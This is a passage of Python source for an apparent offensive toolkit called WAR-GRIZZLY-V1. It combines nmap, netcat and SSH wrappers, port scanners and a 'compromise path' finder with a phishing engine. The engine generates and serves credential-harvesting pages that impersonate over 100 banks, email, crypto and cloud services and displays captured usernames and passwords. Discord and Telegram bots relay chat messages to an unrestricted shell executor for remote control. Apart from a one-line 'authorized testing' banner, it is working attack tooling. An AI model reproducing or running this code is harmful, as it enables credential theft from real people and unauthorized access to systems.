            return CommandExecutor.execute(['nslookup', '-type=' + record_type, domain], timeout=15)
        else:
            return {'success': False, 'output': 'No DNS lookup tool found'}
    
    # ========== WHOIS COMMANDS ==========
    def _cmd_whois(self, args: List[str]) -> Dict[str, Any]:
        """WHOIS lookup"""
        if not args:
            return {'success': False, 'output': 'Usage: whois <domain>'}
        
        if WHOIS_AVAILABLE:
            try:
                result = whois.whois(args[0])
                return {'success': True, 'output': str(result)}
            except Exception as e:
                return {'success': False, 'output': str(e)}
        else:
            return CommandExecutor.execute(['whois', args[0]], timeout=30)
    
    # ========== NMAP COMMANDS ==========
    def _cmd_nmap(self, args: List[str]) -> Dict[str, Any]:
        """Nmap command with all options"""
        if not args:
            return {'success': False, 'output': 'Usage: nmap <target> [options]'}
        
        if not shutil.which('nmap'):
            return {'success': False, 'output': 'nmap not installed. Install with: apt install nmap'}
        
        return CommandExecutor.execute(['nmap'] + args, timeout=600)
    
    # ========== CURL COMMANDS ==========
    def _cmd_curl(self, args: List[str]) -> Dict[str, Any]:
        """Curl command with all options"""
        if not args:
            return {'success': False, 'output': 'Usage: curl [options] <url>'}
        
        return CommandExecutor.execute(['curl'] + args, timeout=60)
    
    # ========== WGET COMMANDS ==========
    def _cmd_wget(self, args: List[str]) -> Dict[str, Any]:
        """Wget command with all options"""
        if not args:
            return {'success': False, 'output': 'Usage: wget [options] <url>'}
        
        return CommandExecutor.execute(['wget'] + args, timeout=300)
    
    # ========== NETCAT COMMANDS ==========
    def _cmd_netcat(self, args: List[str]) -> Dict[str, Any]:
        """Netcat command with all options"""
        if not args:
            return {'success': False, 'output': 'Usage: nc [options] <host> <port>'}
        
        nc_cmd = 'nc' if shutil.which('nc') else 'ncat'
        return CommandExecutor.execute([nc_cmd] + args, timeout=60)
    
    # ========== NETSH COMMANDS (Windows) ==========
    def _cmd_netsh(self, args: List[str]) -> Dict[str, Any]:
        """Netsh command with all options"""
        if not args:
            return {'success': False, 'output': 'Usage: netsh [context] [command]'}
        
        if platform.system().lower() != 'windows':
            return {'success': False, 'output': 'netsh is only available on Windows'}
        
        return CommandExecutor.execute(['netsh'] + args, timeout=60)
    
    # ========== SSH COMMANDS ==========
    def _cmd_ssh(self, args: List[str]) -> Dict[str, Any]:
        """SSH command with all options"""
        if not args:
            return {'success': False, 'output': 'Usage: ssh [user@]host [options]'}
        
        return CommandExecutor.execute(['ssh'] + args, timeout=300)
    
    def _cmd_ssh_connect(self, args: List[str]) -> Dict[str, Any]:
        """Connect via SSH"""
        if len(args) < 3:
            return {'success': False, 'output': 'Usage: ssh_connect <name> <host> <user> [password] [port]'}
        
        name, host, username = args[0], args[1], args[2]
        password = args[3] if len(args) > 3 else None
        port = int(args[4]) if len(args) > 4 else 22
        
        conn_id = str(uuid.uuid4())[:8]
        
        if not PARAMIKO_AVAILABLE:
            return {'success': False, 'output': 'Paramiko not installed. Install with: pip install paramiko'}
        
        try:
            client = paramiko.SSHClient()
            client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            
            if password:
                client.connect(host, port=port, username=username, password=password, timeout=10)
            else:
                client.connect(host, port=port, username=username, timeout=10)
            
            self.ssh_clients[conn_id] = {
                'client': client,
                'name': name,
                'host': host,
                'port': port,
                'username': username
            }
            
            self.db.save_ssh_connection(conn_id, name, host, port, username, password)
            
            return {'success': True, 'output': f"Connected to {host}:{port} as {username} (ID: {conn_id})"}
        except Exception as e:
            return {'success': False, 'output': f"Connection failed: {e}"}
    
    def _cmd_ssh_exec(self, args: List[str]) -> Dict[str, Any]:
        """Execute command via SSH"""
        if len(args) < 2:
            return {'success': False, 'output': 'Usage: ssh_exec <conn_id> <command>'}
        
        conn_id = args[0]
        command = ' '.join(args[1:])
        
        if conn_id not in self.ssh_clients:
            return {'success': False, 'output': 'Not connected. Use ssh_connect first.'}
        
        try:
            client = self.ssh_clients[conn_id]['client']
            stdin, stdout, stderr = client.exec_command(command, timeout=30)
            output = stdout.read().decode()
            error = stderr.read().decode()
            return {'success': True, 'output': output if output else error}
        except Exception as e:
            return {'success': False, 'output': str(e)}
    
    def _cmd_ssh_list(self) -> Dict[str, Any]:
        """List SSH connections"""
        if not self.ssh_clients:
            return {'success': True, 'output': 'No active SSH connections'}
        
        output = "Active SSH Connections:\n" + "-" * 40 + "\n"
        for conn_id, info in self.ssh_clients.items():
            output += f"  • {conn_id}: {info['username']}@{info['host']}:{info['port']} ({info['name']})\n"
        
        return {'success': True, 'output': output}
    
    def _cmd_ssh_disconnect(self, args: List[str]) -> Dict[str, Any]:
        """Disconnect SSH session"""
        if not args:
            for conn_id, info in self.ssh_clients.items():
                try:
                    info['client'].close()
                except:
                    pass
            self.ssh_clients.clear()
            return {'success': True, 'output': 'Disconnected all SSH sessions'}
        
        conn_id = args[0]
        if conn_id in self.ssh_clients:
            try:
                self.ssh_clients[conn_id]['client'].close()
                del self.ssh_clients[conn_id]
                return {'success': True, 'output': f'Disconnected {conn_id}'}
            except Exception as e:
                return {'success': False, 'output': f'Failed to disconnect: {e}'}
        
        return {'success': False, 'output': f'Connection {conn_id} not found'}
    
    # ========== PORT SCANNING COMMANDS ==========
    def _cmd_port_scan(self, args: List[str]) -> Dict[str, Any]:
        """Port scan command"""
        if not args:
            return {'success': False, 'output': 'Usage: scan <target> [start_port] [end_port]'}
        
        target = args[0]
        start_port = int(args[1]) if len(args) > 1 else 1
        end_port = int(args[2]) if len(args) > 2 else 1000
        
        results = self.port_scanner.scan_range(target, start_port, end_port)
        
        open_ports = [r for r in results if r['state'] == 'open']
        
        output = f"""
╔══════════════════════════════════════════════════════════════╗
║                    PORT SCAN RESULTS                          ║
╠══════════════════════════════════════════════════════════════╣
║ Target: {target:<50}║
║ Ports: {start_port}-{end_port:<47}║
║ Open Ports: {len(open_ports):<46}║
╚══════════════════════════════════════════════════════════════╝
"""
        
        if open_ports:
            output += "\nOpen Ports:\n" + "-" * 40 + "\n"
            for port in open_ports:
                output += f"  • {port['port']:5d}/tcp  {port['service']:<15} {port.get('response_time', '')}\n"
        else:
            output += "\nNo open ports found in range.\n"
        
        # Log scan
        self.db.log_scan(target, 'port_scan', {'results': results, 'open_ports': open_ports}, True)
        
        return {'success': True, 'output': output, 'data': {'results': results}}
    
    def _cmd_scan_common(self, args: List[str]) -> Dict[str, Any]:
        """Scan common ports"""
        if not args:
            return {'success': False, 'output': 'Usage: scan_common <target>'}
        
        target = args[0]
        results = self.port_scanner.scan_common(target)
        
        open_ports = [r for r in results if r['state'] == 'open']
        
        output = f"""
╔══════════════════════════════════════════════════════════════╗
║                 COMMON PORT SCAN RESULTS                     ║
╠══════════════════════════════════════════════════════════════╣
║ Target: {target:<50}║
║ Common Ports Scanned: {len(results):<35}║
║ Open Ports: {len(open_ports):<46}║
╚══════════════════════════════════════════════════════════════╝
"""
        
        if open_ports:
            output += "\nOpen Ports:\n" + "-" * 40 + "\n"
            for port in open_ports:
                output += f"  • {port['port']:5d}/tcp  {port['service']:<15}\n"
        else:
            output += "\nNo open common ports found.\n"
        
        self.db.log_scan(target, 'common_port_scan', {'results': results}, True)
        
        return {'success': True, 'output': output, 'data': {'results': results}}
    
    def _cmd_scan_full(self, args: List[str]) -> Dict[str, Any]:
        """Full port scan (1-65535)"""
        if not args:
            return {'success': False, 'output': 'Usage: scan_full <target>'}
        
        target = args[0]
        
        output = f"Scanning all 65535 ports on {target}... This may take a while.\n"
        
        results = self.port_scanner.full_scan(target)
        open_ports = [r for r in results if r['state'] == 'open']
        
        output += f"\nScan complete! Found {len(open_ports)} open ports.\n"
        
        if open_ports:
            output += "\nOpen Ports:\n" + "-" * 40 + "\n"
            for port in open_ports:
                output += f"  • {port['port']:5d}/tcp  {port['service']:<15}\n"
        
        self.db.log_scan(target, 'full_port_scan', {'results': results}, True)
        
        return {'success': True, 'output': output, 'data': {'results': results}}
    
    def _cmd_scan_udp(self, args: List[str]) -> Dict[str, Any]:
        """UDP port scan"""
        if not args:
            return {'success': False, 'output': 'Usage: scan_udp <target>'}
        
        target = args[0]
        results = self.port_scanner.scan_udp(target)
        
        open_ports = [r for r in results if r['state'] == 'open']
        
        output = f"""
╔══════════════════════════════════════════════════════════════╗
║                    UDP SCAN RESULTS                          ║
╠══════════════════════════════════════════════════════════════╣
║ Target: {target:<50}║
║ UDP Ports Scanned: {len(results):<42}║
║ Open Ports: {len(open_ports):<46}║
╚══════════════════════════════════════════════════════════════╝
"""
        
        if open_ports:
            output += "\nOpen UDP Ports:\n" + "-" * 40 + "\n"
            for port in open_ports:
                output += f"  • {port['port']:5d}/udp  {port['service']:<15}\n"
        else:
            output += "\nNo open UDP ports found.\n"
        
        return {'success': True, 'output': output, 'data': {'results': results}}
    
    # ========== PATH ANALYSIS COMMANDS ==========
    def _cmd_path_analysis(self, args: List[str]) -> Dict[str, Any]:
        """Analyze network path to target"""
        if not args:
            return {'success': False, 'output': 'Usage: path <target>'}
        
        target = args[0]
        result = self.path_analyzer.trace_route(target)
        
        if not result['success']:
            return {'success': False, 'output': result.get('output', 'Path analysis failed')}
        
        output = f"""
╔══════════════════════════════════════════════════════════════╗
║                   NETWORK PATH ANALYSIS                      ║
╠══════════════════════════════════════════════════════════════╣
║ Target: {target:<50}║
║ Total Hops: {result['total_hops']:<46}║
╚══════════════════════════════════════════════════════════════╝

Network Path:
"""
        
        for hop in result['hops']:
            if hop['ip'] == '*':
                output += f"  [{hop['hop']:2d}] *  (timeout)\n"
            else:
                output += f"  [{hop['hop']:2d}] {hop['ip']}\n"
        
        # Security analysis
        security = self.path_analyzer.analyze_security_path(target)
        
        if security.get('attack_vectors'):
            output += "\nPotential Attack Vectors:\n" + "-" * 40 + "\n"
            for vector in security['attack_vectors']:
                output += f"  ⚠️  {vector['vector']}: {vector['description']} (Risk: {vector['risk']})\n"
        
        if security.get('recommendations'):
            output += "\nRecommendations:\n" + "-" * 40 + "\n"
            for rec in security['recommendations']:
                output += f"  • {rec}\n"
        
        return {'success': True, 'output': output, 'data': result}
    
    def _cmd_shortest_path(self, args: List[str]) -> Dict[str, Any]:
        """Find shortest path for potential compromise"""
        if len(args) < 2:
            return {'success': False, 'output': 'Usage: shortest_path <source> <target>'}
        
        source = args[0]
        target = args[1]
        
        result = self.path_analyzer.find_shortest_path(source, target)
        
        if not result['success']:
            return {'success': False, 'output': 'Path analysis failed'}
        
        output = f"""
╔══════════════════════════════════════════════════════════════╗
║                   SHORTEST PATH ANALYSIS                     ║
╠══════════════════════════════════════════════════════════════╣
║ Source: {source:<50}║
║ Target: {target:<50}║
║ Total Hops: {result['total_hops']:<46}║
║ Overall Risk: {result['risk_assessment'].get('overall_risk', 'unknown'):<44}║
╚══════════════════════════════════════════════════════════════╝

Shortest Path:
"""
        
        for i, hop in enumerate(result['shortest_path'], 1):
            risk = hop.get('risk', {})
            risk_level = risk.get('level', 'unknown')
            risk_icon = {'low': '🟢', 'medium': '🟡', 'high': '🔴', 'critical': '🔴'}.get(risk_level, '⚪')
            
            output += f"  {risk_icon} [{i:2d}] {hop['ip']} ({risk_level})\n"
        
        if result['risk_assessment'].get('risk_factors'):
            output += "\nRisk Factors:\n" + "-" * 40 + "\n"
            for risk in result['risk_assessment']['risk_factors']:
                output += f"  ⚠️  {risk['ip']}: {risk['level']} risk\n"
        
        return {'success': True, 'output': output, 'data': result}
    
    # ========== PHISHING COMMANDS ==========
    def _cmd_generate_phishing(self, platform: str, args: List[str]) -> Dict[str, Any]:
        """Generate phishing link for platform"""
        link_id = str(uuid.uuid4())[:8]
        
        # Get template
        template = self.phishing_engine.get_template(platform)
        if not template:
            return {'success': False, 'output': f'Unknown platform: {platform}'}
        
        # Save link
        url = f"http://localhost:8080/{link_id}"
        self.db.save_phishing_link(link_id, platform, url, platform)
        
        # Optionally start server
        if args and args[0] == 'start':
            port = int(args[1]) if len(args) > 1 else 8080
            success = self.phishing_engine.start_server(link_id, platform, port)
            if success:
                url = self.phishing_engine.get_url()
        
        return {
            'success': True,
            'link_id': link_id,
            'platform': platform,
            'url': url,
            'output': f"""
╔══════════════════════════════════════════════════════════════╗
║                   PHISHING LINK GENERATED                    ║
╠══════════════════════════════════════════════════════════════╣
║ Link ID: {link_id:<50}║
║ Platform: {platform:<49}║
║ URL: {url:<54}║
╚══════════════════════════════════════════════════════════════╝

To start the phishing server:
  phishing_start {link_id} [port]

Available templates: {len(self.phishing_engine.templates)}

⚠️ SECURITY AWARENESS TEST - Use only for authorized testing
"""
        }
    
    def _cmd_phish_list(self) -> Dict[str, Any]:
        """List available phishing templates"""
        templates = self.phishing_engine.list_templates()
        
        output = f"""
╔══════════════════════════════════════════════════════════════╗
║              AVAILABLE PHISHING TEMPLATES                    ║
╠══════════════════════════════════════════════════════════════╣
║ Total Templates: {len(templates):<44}║
╚══════════════════════════════════════════════════════════════╝

Templates:
"""
        
        # Group by category
        categories = {
            'Social Media': ['facebook', 'instagram', 'twitter', 'tiktok', 'snapchat', 'linkedin', 'reddit', 'pinterest', 'discord', 'telegram', 'whatsapp', 'signal', 'wechat', 'line', 'kik', 'viber', 'skype', 'zoom', 'teams', 'slack'],
            'Email': ['gmail', 'yahoo', 'outlook', 'hotmail', 'aol', 'protonmail', 'icloud', 'zoho', 'yandex', 'mail_com'],
            'Financial': ['paypal', 'venmo', 'cashapp', 'zelle', 'bank_of_america', 'wells_fargo', 'chase', 'citi', 'capital_one', 'american_express', 'coinbase', 'binance', 'kraken', 'metamask', 'robinhood'],
            'Tech': ['google', 'microsoft', 'apple', 'amazon', 'netflix', 'spotify', 'adobe', 'dropbox', 'github', 'gitlab', 'bitbucket', 'cloudflare', 'digitalocean', 'heroku', 'vercel', 'netlify'],
            'Gaming': ['steam', 'epic_games', 'playstation', 'xbox', 'nintendo', 'riot_games', 'blizzard', 'ea', 'ubisoft', 'roblox', 'minecraft', 'fortnite'],
            'Shopping': ['ebay', 'walmart', 'target', 'best_buy', 'home_depot', 'lowes', 'costco', 'alibaba', 'aliexpress', 'wish', 'etsy', 'shopify'],
            'Travel': ['airbnb', 'booking', 'expedia', 'tripadvisor', 'uber', 'lyft', 'delta', 'united', 'american_airlines', 'marriott', 'hilton'],
            'Crypto': ['bitcoin', 'ethereum', 'solana', 'cardano', 'polkadot', 'chainlink', 'uniswap', 'opensea'],
            'Cloud': ['aws', 'azure', 'gcp', 'oracle_cloud', 'ibm_cloud', 'alibaba_cloud'],
            'Enterprise': ['salesforce', 'hubspot', 'zendesk', 'jira', 'confluence', 'trello', 'asana', 'notion', 'airtable', 'monday']
        }
        
        for category, items in categories.items():
            available = [i for i in items if i in templates]
            if available:
                output += f"\n  {category}:\n"
                for item in available:
                    output += f"    • phish_{item}\n"
        
        return {'success': True, 'output': output}
    
    def _cmd_phishing_start(self, args: List[str]) -> Dict[str, Any]:
        """Start phishing server"""
        if not args:
            return {'success': False, 'output': 'Usage: phishing_start <link_id> [port]'}
        
        link_id = args[0]
        port = int(args[1]) if len(args) > 1 else 8080
        
        # Get platform from database
        self.db.cursor.execute('SELECT platform FROM phishing_links WHERE id = ?', (link_id,))
        row = self.db.cursor.fetchone()
        
        if not row:
            return {'success': False, 'output': f'Link {link_id} not found'}
        
        platform = row['platform']
        success = self.phishing_engine.start_server(link_id, platform, port)
        
        if success:
            return {
                'success': True,
                'url': self.phishing_engine.get_url(),
                'output': f"""
╔══════════════════════════════════════════════════════════════╗
║                   PHISHING SERVER STARTED                    ║
╠══════════════════════════════════════════════════════════════╣
║ Link ID: {link_id:<50}║
║ Platform: {platform:<49}║
║ URL: {self.phishing_engine.get_url():<54}║
╚══════════════════════════════════════════════════════════════╝

Captured credentials will be logged.
Use 'phishing_creds' to view captured credentials.
"""
            }
        else:
            return {'success': False, 'output': 'Failed to start server'}
    
    def _cmd_phishing_stop(self) -> Dict[str, Any]:
        """Stop phishing server"""
        self.phishing_engine.stop_server()
        return {'success': True, 'output': 'Phishing server stopped'}
    
    def _cmd_phishing_status(self) -> Dict[str, Any]:
        """Get phishing server status"""
        return {
            'success': True,
            'output': f"""
╔══════════════════════════════════════════════════════════════╗
║                   PHISHING SERVER STATUS                     ║
╠══════════════════════════════════════════════════════════════╣
║ Running: {self.phishing_engine.running:<50}║
║ URL: {self.phishing_engine.get_url() if self.phishing_engine.running else 'N/A':<54}║
║ Link ID: {self.phishing_engine.link_id or 'N/A':<50}║
╚══════════════════════════════════════════════════════════════╝
"""
        }
    
    def _cmd_phishing_creds(self) -> Dict[str, Any]:
        """View captured credentials"""
        self.db.cursor.execute('''
            SELECT * FROM captured_credentials ORDER BY timestamp DESC LIMIT 50
        ''')
        rows = self.db.cursor.fetchall()
        
        if not rows:
            return {'success': True, 'output': 'No captured credentials yet'}
        
        output = """
╔══════════════════════════════════════════════════════════════╗
║                   CAPTURED CREDENTIALS                       ║
╠══════════════════════════════════════════════════════════════╣
"""
        
        for row in rows:
            output += f"║ [{row['timestamp'][:19]}] {row['username']}:{row['password']:<30}║\n"
        
        output += "╚══════════════════════════════════════════════════════════════╝\n"
        
        return {'success': True, 'output': output}
    
    # ========== THREAT DETECTION COMMANDS ==========
    def _cmd_threats(self, args: List[str]) -> Dict[str, Any]:
        """View threat log"""
        limit = int(args[0]) if args else 20
        threats = self.db.get_threats(limit)
        
        if not threats:
            return {'success': True, 'output': 'No threats detected'}
        
        output = """
╔══════════════════════════════════════════════════════════════╗
║                      THREAT LOG                              ║
╠══════════════════════════════════════════════════════════════╣
"""
        
        for threat in threats:
            severity = threat.get('severity', 'unknown')
            icon = {'high': '🔴', 'critical': '🔴', 'medium': '🟡', 'low': '🟢'}.get(severity, '⚪')
            output += f"║ {icon} [{threat.get('timestamp', '')[:19]}] {threat.get('threat_type', 'unknown'):<30}║\n"
            output += f"║    Source: {threat.get('source_ip', 'unknown'):<45}║\n"
        
        output += "╚══════════════════════════════════════════════════════════════╝\n"
        
        return {'success': True, 'output': output}
    
    def _cmd_threat_summary(self) -> Dict[str, Any]:
        """Get threat summary"""
        summary = self.threat_engine.get_threat_summary()
        
        output = f"""
╔══════════════════════════════════════════════════════════════╗
║                    THREAT SUMMARY                            ║
╠══════════════════════════════════════════════════════════════╣
║ Total Threats: {summary['total_threats']:<44}║
╚══════════════════════════════════════════════════════════════╝

By Type:
"""
        for threat_type, count in summary['by_type'].items():
            output += f"  • {threat_type}: {count}\n"
        
        output += "\nBy Severity:\n"
        for severity, count in summary['by_severity'].items():
            output += f"  • {severity}: {count}\n"
        
        return {'success': True, 'output': output}
    
    def _cmd_analyze_traffic(self, args: List[str]) -> Dict[str, Any]:
        """Analyze traffic for threats"""
        if len(args) < 2:
            return {'success': False, 'output': 'Usage: analyze_traffic <source_ip> <target_ip> [packet_rate] [unique_ports]'}
        
        traffic_data = {
            'source_ip': args[0],
            'target_ip': args[1],
            'packet_rate': int(args[2]) if len(args) > 2 else 0,
            'unique_ports': int(args[3]) if len(args) > 3 else 0
        }
        
        alerts = self.threat_engine.analyze_traffic_pattern(traffic_data)
        
        if not alerts:
            return {'success': True, 'output': 'No threats detected in traffic pattern'}
        
        output = """
╔══════════════════════════════════════════════════════════════╗
║                   TRAFFIC ANALYSIS RESULTS                   ║
╠══════════════════════════════════════════════════════════════╣
"""
        
        for alert in alerts:
            output += f"║ ⚠️  {alert.threat_type.upper():<52}║\n"
            output += f"║    Severity: {alert.severity:<45}║\n"
            output += f"║    {alert.description[:60]:<60}║\n"
        
        output += "╚══════════════════════════════════════════════════════════════╝\n"
        
        return {'success': True, 'output': output}
    
    # ========== REPORT COMMANDS ==========
    def _cmd_report(self, args: List[str]) -> Dict[str, Any]:
        """Generate report"""
        if not args:
            return {'success': False, 'output': 'Usage: report <scan|threats> [format]'}
        
        report_type = args[0].lower()
        format_type = args[1].lower() if len(args) > 1 else 'txt'
        
        if report_type == 'scan':
            return self._cmd_report_scan(args[1:])
        elif report_type == 'threats':
            return self._cmd_report_threats(args[1:])
        else:
            return {'success': False, 'output': f'Unknown report type: {report_type}'}
    
    def _cmd_report_scan(self, args: List[str]) -> Dict[str, Any]:
        """Generate scan report"""
        if not args:
            return {'success': False, 'output': 'Usage: report_scan <target> [format]'}
        
        target = args[0]
        format_type = args[1].lower() if len(args) > 1 else 'txt'
        
        # Get recent scan results
        self.db.cursor.execute('''
            SELECT * FROM scan_results WHERE target = ? ORDER BY timestamp DESC LIMIT 1
        ''', (target,))
        row = self.db.cursor.fetchone()
        
        if not row:
            return {'success': False, 'output': f'No scan results found for {target}'}
        
        results = json.loads(row['results']) if row['results'] else {}
        
        filepath = self.report_gen.generate_scan_report(target, results, format_type)
        
        return {
            'success': True,
            'output': f"Report generated: {filepath}",
            'filepath': filepath
        }
    
    def _cmd_report_threats(self, args: List[str]) -> Dict[str, Any]:
        """Generate threat report"""
        format_type = args[0].lower() if args else 'txt'
        
        filepath = self.report_gen.generate_threat_report(format_type)
        
        return {
            'success': True,
            'output': f"Threat report generated: {filepath}",
            'filepath': filepath
        }
    
    # ========== SYSTEM COMMANDS ==========
    def _cmd_status(self) -> Dict[str, Any]:
        """Get system status"""
        stats = self.db.get_statistics()
        
        output = f"""
╔══════════════════════════════════════════════════════════════╗
║                WAR-GRIZZLY-V1 SYSTEM STATUS                  ║
╠══════════════════════════════════════════════════════════════╣
║ Version: {VERSION:<50}║
║ Platform: {platform.system() + ' ' + platform.release():<47}║
║ Python: {platform.python_version():<50}║
╠══════════════════════════════════════════════════════════════╣
║ DATABASE STATISTICS                                          ║
╠══════════════════════════════════════════════════════════════╣
║ Total Commands: {stats.get('total_commands', 0):<43}║
║ Total Scans: {stats.get('total_scans', 0):<46}║
║ Threats Detected: {stats.get('total_threats', 0):<42}║
║ Phishing Links: {stats.get('phishing_links', 0):<43}║
║ Captured Credentials: {stats.get('captured_credentials', 0):<37}║
║ SSH Connections: {stats.get('ssh_connections', 0):<43}║
║ Port Scans: {stats.get('port_scans', 0):<47}║
║ Reports Generated: {stats.get('reports_generated', 0):<40}║
╠══════════════════════════════════════════════════════════════╣
║ ACTIVE SERVICES                                              ║
╠══════════════════════════════════════════════════════════════╣
║ Phishing Server: {'✅ Running' if self.phishing_engine.running else '❌ Stopped':<39}║
║ SSH Sessions: {len(self.ssh_clients):<44}║
║ Active Generators: {len(self.active_traffic):<38}║
╠══════════════════════════════════════════════════════════════╣
║ DEPENDENCIES                                                 ║
╠══════════════════════════════════════════════════════════════╣
║ Scapy: {'✅' if SCAPY_AVAILABLE else '❌':<53}║
║ Paramiko: {'✅' if PARAMIKO_AVAILABLE else '❌':<50}║
║ Discord: {'✅' if DISCORD_AVAILABLE else '❌':<50}║
║ Telegram: {'✅' if TELETHON_AVAILABLE else '❌':<49}║
║ Slack: {'✅' if SLACK_AVAILABLE else '❌':<52}║
║ Flask: {'✅' if WEB_AVAILABLE else '❌':<52}║
║ WhoIs: {'✅' if WHOIS_AVAILABLE else '❌':<52}║
╚══════════════════════════════════════════════════════════════╝
"""
        return {'success': True, 'output': output}
    
    def _cmd_help(self) -> Dict[str, Any]:
        """Get help"""
        help_text = f"""
{Colors.BOLD}{Colors.RED}╔══════════════════════════════════════════════════════════════════════════════╗
║                        🐻 WAR-GRIZZLY-V1 COMMAND HELP                          ║
╚══════════════════════════════════════════════════════════════════════════════╝{Colors.RESET}

{Colors.CYAN}🌐 NETWORK COMMANDS:{Colors.RESET}
  ping <host> [count]           - ICMP ping
  traceroute <host>             - Trace network path
  dig <domain> [type]           - DNS lookup
  whois <domain>                - WHOIS information

{Colors.CYAN}🔍 SCANNING COMMANDS:{Colors.RESET}
  nmap [options] <target>       - Full Nmap scanning
  scan <target> [start] [end]   - Port scan range
  scan_common <target>          - Scan common ports
  scan_full <target>            - Full port scan (1-65535)
  scan_udp <target>             - UDP port scan

{Colors.MAGENTA}📍 PATH ANALYSIS:{Colors.RESET}
  path <target>                 - Analyze network path
  shortest_path <source> <target> - Find shortest compromise path

{Colors.RED}🎣 PHISHING COMMANDS:{Colors.RESET}
  phish_<platform> [start] [port] - Generate phishing link
    Platforms: facebook, instagram, twitter, gmail, paypal, etc.
  phish_list                    - List all templates (100+)
  phishing_start <link_id> [port] - Start phishing server
  phishing_stop                 - Stop phishing server
  phishing_status               - Check server status
  phishing_creds                - View captured credentials

{Colors.YELLOW}⚠️  THREAT DETECTION:{Colors.RESET}
  threats [limit]               - View threat log
  threat_summary                - Get threat summary
  analyze_traffic <src> <dst>   - Analyze traffic pattern

{Colors.GREEN}📊 REPORTING:{Colors.RESET}
  report <scan|threats> [format] - Generate report
  report_scan <target> [format] - Generate scan report
  report_threats [format]       - Generate threat report

{Colors.BLUE}🔐 SSH COMMANDS:{Colors.RESET}
  ssh [user@]host [options]     - SSH client
  ssh_connect <name> <host> <user> [pass] - Connect
  ssh_exec <conn_id> <command>  - Execute command
  ssh_list                      - List connections
  ssh_disconnect [conn_id]      - Disconnect

{Colors.WHITE}🌐 DATA TRANSFER:{Colors.RESET}
  curl [options] <url>          - HTTP requests
  wget [options] <url>          - File download
  nc [options] <host> <port>    - Netcat
  netsh [context] [command]     - Windows network (Windows only)

{Colors.WHITE}📊 SYSTEM COMMANDS:{Colors.RESET}
  status                        - System status
  history [limit]               - Command history
  clear                         - Clear screen
  help                          - This help menu

{Colors.DIM}Examples:
  ping google.com
  traceroute 8.8.8.8
  scan 192.168.1.1 1 1000
  path 192.168.1.1
  shortest_path 10.0.0.1 192.168.1.1
  phish_facebook start 8080
  nmap -sS -p 80,443 192.168.1.1
  curl -X GET https://api.github.com
  report scan 192.168.1.1 html{Colors.RESET}
"""
        return {'success': True, 'output': help_text}
    
    def _cmd_history(self, args: List[str]) -> Dict[str, Any]:
        """Get command history"""
        limit = int(args[0]) if args else 20
        history = self.db.get_command_history(limit)
        
        if not history:
            return {'success': True, 'output': 'No command history'}
        
        output = """
╔══════════════════════════════════════════════════════════════╗
║                     COMMAND HISTORY                          ║
╠══════════════════════════════════════════════════════════════╣
"""
        
        for i, cmd in enumerate(history, 1):
            status = "✅" if cmd['success'] else "❌"
            output += f"║ {i:2d}. {status} [{cmd['timestamp'][:19]}] {cmd['command'][:40]:<40}║\n"
        
        output += "╚══════════════════════════════════════════════════════════════╝\n"
        
        return {'success': True, 'output': output}
    
    def _cmd_generic(self, command: str) -> Dict[str, Any]:
        """Execute generic shell command"""
        return CommandExecutor.execute(command, shell=True, timeout=60)

# =====================
# DISCORD BOT
# =====================
class DiscordBot:
    """Discord bot integration"""
    
    def __init__(self, handler: CommandHandler, db: DatabaseManager):
        self.handler = handler
        self.db = db
        self.bot = None
        self.running = False
        self.config = {}
    
    def load_config(self):
        """Load Discord configuration"""
        config_file = os.path.join(CONFIG_DIR, "discord.json")
        try:
            if os.path.exists(config_file):
                with open(config_file, 'r') as f:
                    self.config = json.load(f)
        except Exception as e:
            logger.error(f"Failed to load Discord config: {e}")
    
    def save_config(self, token: str, prefix: str = "!"):
        """Save Discord configuration"""
        self.config = {"token": token, "prefix": prefix, "enabled": True}
        config_file = os.path.join(CONFIG_DIR, "discord.json")
        try:
            with open(config_file, 'w') as f:
                json.dump(self.config, f, indent=4)
            return True
        except Exception as e:
            logger.error(f"Failed to save Discord config: {e}")
            return False
    
    async def start(self):
        """Start Discord bot"""
        if not DISCORD_AVAILABLE:
            logger.error("Discord.py not installed")
            return False
        
        if not self.config.get('token'):
            logger.error("Discord token not configured")
            return False
        
        try:
            intents = discord.Intents.default()
            intents.message_content = True
            
            self.bot = commands.Bot(command_prefix=self.config.get('prefix', '!'), intents=intents)
            
            @self.bot.event
            async def on_ready():
                logger.info(f'Discord bot logged in as {self.bot.user}')
                self.running = True
                await self.bot.change_presence(
                    activity=discord.Activity(
                        type=discord.ActivityType.watching,
                        name="for threats | !help"
                    )
                )
            
            @self.bot.event
            async def on_message(message):
                if message.author.bot:
                    return
                
                if message.content.startswith(self.config.get('prefix', '!')):
                    cmd = message.content[1:].strip()
                    result = self.handler.execute_command(cmd, f"discord/{message.author.name}")
                    
                    output = result.get('output', '')
                    if len(output) > 1900:
                        output = output[:1900] + "...\n(truncated)"
                    
                    embed = discord.Embed(
                        title="🐻 War-Grizzly Response",
                        description=f"```{output}```",
                        color=0x8B0000
                    )
                    embed.set_footer(text=f"Execution time: {result.get('execution_time', 0):.2f}s")
                    await message.channel.send(embed=embed)
                
                await self.bot.process_commands(message)
            
            await self.bot.start(self.config['token'])
            return True
            
        except Exception as e:
            logger.error(f"Failed to start Discord bot: {e}")
            return False
    
    def start_bot_thread(self):
        """Start Discord bot in background thread"""
        if self.config.get('enabled') and self.config.get('token'):
            thread = threading.Thread(target=self._run_bot, daemon=True)
            thread.start()
            logger.info("Discord bot started in background thread")
            return True
        return False
    
    def _run_bot(self):
        """Run Discord bot in thread"""
        try:
            asyncio.run(self.start())
        except Exception as e:
            logger.error(f"Discord bot error: {e}")

# =====================
# TELEGRAM BOT
# =====================
class TelegramBot:
    """Telegram bot integration"""
    
    def __init__(self, handler: CommandHandler, db: DatabaseManager):
        self.handler = handler
        self.db = db
        self.client = None
        self.running = False
        self.config = {}
    
    def load_config(self):
        """Load Telegram configuration"""
        config_file = os.path.join(CONFIG_DIR, "telegram.json")
        try:
            if os.path.exists(config_file):
                with open(config_file, 'r') as f:
                    self.config = json.load(f)
        except Exception as e:
            logger.error(f"Failed to load Telegram config: {e}")
    
    def save_config(self, api_id: str, api_hash: str, bot_token: str = None):
        """Save Telegram configuration"""
        self.config = {
            "api_id": api_id,
            "api_hash": api_hash,
            "bot_token": bot_token,
            "enabled": True
        }
        config_file = os.path.join(CONFIG_DIR, "telegram.json")
        try:
            with open(config_file, 'w') as f:
                json.dump(self.config, f, indent=4)
            return True
        except Exception as e:
            logger.error(f"Failed to save Telegram config: {e}")
            return False
    
    async def start(self):
        """Start Telegram bot"""
        if not TELETHON_AVAILABLE:
